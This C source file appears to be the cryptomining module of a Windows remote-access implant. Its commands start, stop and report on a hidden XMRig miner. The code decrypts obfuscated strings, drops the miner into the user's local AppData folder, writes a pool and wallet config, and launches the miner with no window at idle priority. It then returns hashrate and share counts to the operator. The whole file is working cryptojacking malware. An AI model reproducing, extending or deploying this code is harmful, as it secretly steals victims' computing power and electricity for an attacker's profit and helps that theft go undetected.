#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <winhttp.h>
#include <shlobj.h>

#pragma comment(lib, "winhttp.lib")

/* ── XMRig Cryptominer ─────────────────────────────────────────────────
 * cmd_miner_start: args = [pool_url, wallet_address, worker_name, max_cpu_percent]
 *   - Downloads XMRig if not present
 *   - Writes config.json
 *   - Spawns XMRig process
 *
 * cmd_miner_stop: Kills XMRig process, cleans up
 * cmd_miner_status: Returns hashrate + shares info from XMRig HTTP API
 * ─────────────────────────────────────────────────────────────────────── */

/* ── Global state ──────────────────────────────────────────────────── */

typedef struct {
    volatile LONG   running;
    HANDLE          process_handle;
    DWORD           process_id;
    char            miner_dir[MAX_PATH];
    char            miner_exe[MAX_PATH];
    char            config_path[MAX_PATH];
    int             api_port;
} miner_state_t;

static miner_state_t g_miner = {0};

/* ── JSON string sanitizer ────────────────────────────────────────── */

static void json_escape_string(const char *src, char *dst, size_t dst_len) {
    size_t j = 0;
    for (size_t i = 0; src[i] && j + 2 < dst_len; i++) {
        if (src[i] == '"' || src[i] == '\\') {
            dst[j++] = '\\';
        }
        dst[j++] = src[i];
    }
    dst[j] = '\0';
}

/* ── Helpers ───────────────────────────────────────────────────────── */

static int get_miner_dir(char *buf, size_t len) {
    char appdata[MAX_PATH];
    if (FAILED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, appdata)))
        return -1;
    char dir_name[64];
    obf_decrypt_to(OBF_MINER_DIR, dir_name, sizeof(dir_name));
    snprintf(buf, len, "%s\\%s", appdata, dir_name);
    obf_wipe(dir_name, sizeof(dir_name));
    CreateDirectoryA(buf, NULL);
    return 0;
}

/* Write config.json for XMRig */
static int write_miner_config(const char *path, const char *pool,
                               const char *wallet, const char *worker,
                               int max_cpu, int api_port) {
    FILE *f = fopen(path, "w");
    if (!f) return -1;

    /* Escape user-supplied strings to prevent JSON injection */
    char esc_pool[512], esc_wallet[512], esc_worker[256];
    json_escape_string(pool, esc_pool, sizeof(esc_pool));
    json_escape_string(wallet, esc_wallet, sizeof(esc_wallet));
    json_escape_string(worker, esc_worker, sizeof(esc_worker));

    fprintf(f,
        "{\n"
        "  \"autosave\": false,\n"
        "  \"donate-level\": 0,\n"
        "  \"donate-over-proxy\": 0,\n"
        "  \"cpu\": {\n"
        "    \"enabled\": true,\n"
        "    \"max-threads-hint\": %d\n"
        "  },\n"
        "  \"opencl\": false,\n"
        "  \"cuda\": false,\n"
        "  \"pools\": [\n"
        "    {\n"
        "      \"url\": \"%s\",\n"
        "      \"user\": \"%s\",\n"
        "      \"pass\": \"%s\",\n"
        "      \"keepalive\": true,\n"
        "      \"tls\": false\n"
        "    }\n"
        "  ],\n"
        "  \"http\": {\n"
        "    \"enabled\": true,\n"
        "    \"host\": \"127.0.0.1\",\n"
        "    \"port\": %d,\n"
        "    \"access-token\": null,\n"
        "    \"restricted\": true\n"
        "  },\n"
        "  \"print-time\": 0,\n"
        "  \"background\": false,\n"
        "  \"colors\": false,\n"
        "  \"title\": false,\n"
        "  \"syslog\": false\n"
        "}\n",
        max_cpu, esc_pool, esc_wallet, esc_worker, api_port
    );

    fclose(f);
    return 0;
}

/* Query XMRig HTTP API for status */
static char *query_miner_api(int port) {
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_NO_PROXY,
                                      WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return NULL;

    WinHttpSetTimeouts(hSession, 3000, 3000, 3000, 3000);

    HINTERNET hConnect = WinHttpConnect(hSession, L"127.0.0.1", (INTERNET_PORT)port, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return NULL;
    }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/2/summary",
                                             NULL, WINHTTP_NO_REFERER,
                                             WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return NULL;
    }

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                             WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return NULL;
    }

    /* Read response */
    char *body = NULL;
    size_t total = 0;
    DWORD bytes_read;
    char chunk[4096];

    while (WinHttpReadData(hRequest, chunk, sizeof(chunk), &bytes_read) && bytes_read > 0) {
        char *tmp = (char *)realloc(body, total + bytes_read + 1);
        if (!tmp) { free(body); body = NULL; break; }
        body = tmp;
        memcpy(body + total, chunk, bytes_read);
        total += bytes_read;
        body[total] = '\0';
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return body;
}

/* Simple JSON value extractor (finds "key":value in flat JSON) */
static double json_get_number(const char *json, const char *key) {
    char pattern[128];
    snprintf(pattern, sizeof(pattern), "\"%s\":", key);
    const char *p = strstr(json, pattern);
    if (!p) return 0.0;
    p += strlen(pattern);
    while (*p == ' ' || *p == '\t') p++;
    return atof(p);
}

/* ── cmd_miner_start ────────────────────────────────────────────────── */

int cmd_miner_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    /* Atomically claim the running slot (prevents TOCTOU race) */
    if (InterlockedCompareExchange(&g_miner.running, 1, 0) != 0) {
        char msg_buf[64];
        obf_decrypt_to(OBF_MINER_ALREADY, msg_buf, sizeof(msg_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return -1;
    }

    if (task->num_args < 2 || !task->args[0] || !task->args[1]) {
        InterlockedExchange(&g_miner.running, 0);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("bad args: <pool> <wallet> [worker] [cpu%]");
        return -1;
    }

    const char *pool_url   = task->args[0];
    const char *wallet     = task->args[1];
    const char *worker     = (task->num_args >= 3 && task->args[2]) ? task->args[2] : "worker";
    int max_cpu            = (task->num_args >= 4 && task->args[3]) ? atoi(task->args[3]) : 50;

    if (max_cpu < 1)   max_cpu = 1;
    if (max_cpu > 100) max_cpu = 100;

    /* Setup directories */
    if (get_miner_dir(g_miner.miner_dir, sizeof(g_miner.miner_dir)) != 0) {
        InterlockedExchange(&g_miner.running, 0);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 201: mkdir");
        return -1;
    }

    {
        char exe_name[64];
        obf_decrypt_to(OBF_MINER_EXE, exe_name, sizeof(exe_name));
        snprintf(g_miner.miner_exe, sizeof(g_miner.miner_exe), "%s\\%s", g_miner.miner_dir, exe_name);
        obf_wipe(exe_name, sizeof(exe_name));
    }
    snprintf(g_miner.config_path, sizeof(g_miner.config_path), "%s\\config.json", g_miner.miner_dir);

    /* Check if xmrig binary exists */
    DWORD attr = GetFileAttributesA(g_miner.miner_exe);
    if (attr == INVALID_FILE_ATTRIBUTES) {
        InterlockedExchange(&g_miner.running, 0);
        result->success = false;
        result->error_code = -1;
        char msg[512];
        snprintf(msg, sizeof(msg),
                 "XMRig binary not found at %s. Upload it first using the file manager.",
                 g_miner.miner_exe);
        result->error_message = _strdup(msg);
        return -1;
    }

    /* Pick a random API port */
    g_miner.api_port = 40000 + (rand() % 10000);

    /* Write config */
    if (write_miner_config(g_miner.config_path, pool_url, wallet, worker,
                            max_cpu, g_miner.api_port) != 0) {
        InterlockedExchange(&g_miner.running, 0);
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("ERR 202: config write");
        return -1;
    }

    /* Build command line */
    char cmdline[1024];
    snprintf(cmdline, sizeof(cmdline), "\"%s\" --config=\"%s\"",
             g_miner.miner_exe, g_miner.config_path);

    /* Launch XMRig hidden */
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    memset(&pi, 0, sizeof(pi));

    if (!CreateProcessA(NULL, cmdline, NULL, NULL, FALSE,
                         CREATE_NO_WINDOW | IDLE_PRIORITY_CLASS,
                         NULL, g_miner.miner_dir, &si, &pi)) {
        InterlockedExchange(&g_miner.running, 0);
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("ERR 203: launch");
        DeleteFileA(g_miner.config_path);
        return -1;
    }

    CloseHandle(pi.hThread);
    g_miner.process_handle = pi.hProcess;
    g_miner.process_id = pi.dwProcessId;
    /* running is already 1 from CAS above */

    {
        char fmt_buf[128];
        obf_decrypt_to(OBF_MINER_STARTED_FMT, fmt_buf, sizeof(fmt_buf));
        char msg[512];
        snprintf(msg, sizeof(msg), fmt_buf,
                 (unsigned long)pi.dwProcessId, pool_url, max_cpu, g_miner.api_port);
        obf_wipe(fmt_buf, sizeof(fmt_buf));
        result->success = true;
        result->output  = _strdup(msg);
    }
    return 0;
}

/* ── cmd_miner_stop ─────────────────────────────────────────────────── */

int cmd_miner_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task;
    (void)cwd;

    if (!InterlockedCompareExchange(&g_miner.running, 0, 0)) {
        char msg_buf[64];
        obf_decrypt_to(OBF_MINER_NOT_RUNNING, msg_buf, sizeof(msg_buf));
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup(msg_buf);
        obf_wipe(msg_buf, sizeof(msg_buf));
        return -1;
    }

    /* Terminate miner process */
    if (g_miner.process_handle) {
        TerminateProcess(g_miner.process_handle, 0);
        WaitForSingleObject(g_miner.process_handle, 5000);
        CloseHandle(g_miner.process_handle);
        g_miner.process_handle = NULL;
    }

    /* Clean up config file */
    if (g_miner.config_path[0]) {
        DeleteFileA(g_miner.config_path);
    }

    DWORD pid = g_miner.process_id;
    g_miner.process_id = 0;
    InterlockedExchange(&g_miner.running, 0);

    {
        char fmt_buf[64];
        obf_decrypt_to(OBF_MINER_STOPPED_FMT, fmt_buf, sizeof(fmt_buf));
        char msg[256];
        snprintf(msg, sizeof(msg), fmt_buf, (unsigned long)pid);
        obf_wipe(fmt_buf, sizeof(fmt_buf));
        result->success = true;
        result->output  = _strdup(msg);
    }
    return 0;
}

/* ── cmd_miner_status ───────────────────────────────────────────────── */

int cmd_miner_status(const task_t *task, task_result_t *result, char *cwd) {
    (void)task;
    (void)cwd;

    if (!InterlockedCompareExchange(&g_miner.running, 0, 0)) {
        result->success = true;
        result->output = _strdup("{\"running\":false}");
        return 0;
    }

    /* Check if process is still alive */
    DWORD exit_code = 0;
    if (g_miner.process_handle) {
        GetExitCodeProcess(g_miner.process_handle, &exit_code);
        if (exit_code != STILL_ACTIVE) {
            CloseHandle(g_miner.process_handle);
            g_miner.process_handle = NULL;
            g_miner.process_id = 0;
            InterlockedExchange(&g_miner.running, 0);
            result->success = true;
            result->output = _strdup("{\"running\":false,\"error\":\"Process exited\"}");
            return 0;
        }
    }

    /* Query XMRig HTTP API */
    char *api_json = query_miner_api(g_miner.api_port);
    if (!api_json) {
        char msg[256];
        snprintf(msg, sizeof(msg),
                 "{\"running\":true,\"pid\":%lu,\"error\":\"API not responding\"}",
                 (unsigned long)g_miner.process_id);
        result->success = true;
        result->output = _strdup(msg);
        return 0;
    }

    /* Extract key metrics */
    double hashrate_10s = 0, hashrate_60s = 0, hashrate_15m = 0;
    double accepted = 0, rejected = 0;
    double uptime = 0;

    /* Find hashrate array in "total" section */
    const char *hr = strstr(api_json, "\"hashrate\"");
    if (hr) {
        const char *total = strstr(hr, "\"total\"");
        if (total) {
            const char *arr = strchr(total, '[');
            if (arr) {
                sscanf(arr, "[%lf,%lf,%lf", &hashrate_10s, &hashrate_60s, &hashrate_15m);
            }
        }
    }

    /* Find results */
    const char *res = strstr(api_json, "\"results\"");
    if (res) {
        const char *diff_current = strstr(res, "\"shares_good\"");
        if (diff_current) {
            accepted = json_get_number(api_json, "shares_good");
        }
        rejected = json_get_number(api_json, "shares_total") - accepted;
        if (rejected < 0) rejected = 0;
    }

    uptime = json_get_number(api_json, "uptime");

    char msg[1024];
    snprintf(msg, sizeof(msg),
             "{\"running\":true,\"pid\":%lu,"
             "\"hashrate_10s\":%.1f,\"hashrate_60s\":%.1f,\"hashrate_15m\":%.1f,"
             "\"accepted\":%.0f,\"rejected\":%.0f,\"uptime\":%.0f}",
             (unsigned long)g_miner.process_id,
             hashrate_10s, hashrate_60s, hashrate_15m,
             accepted, rejected, uptime);

    free(api_json);
    result->success = true;
    result->output  = _strdup(msg);
    return 0;
}
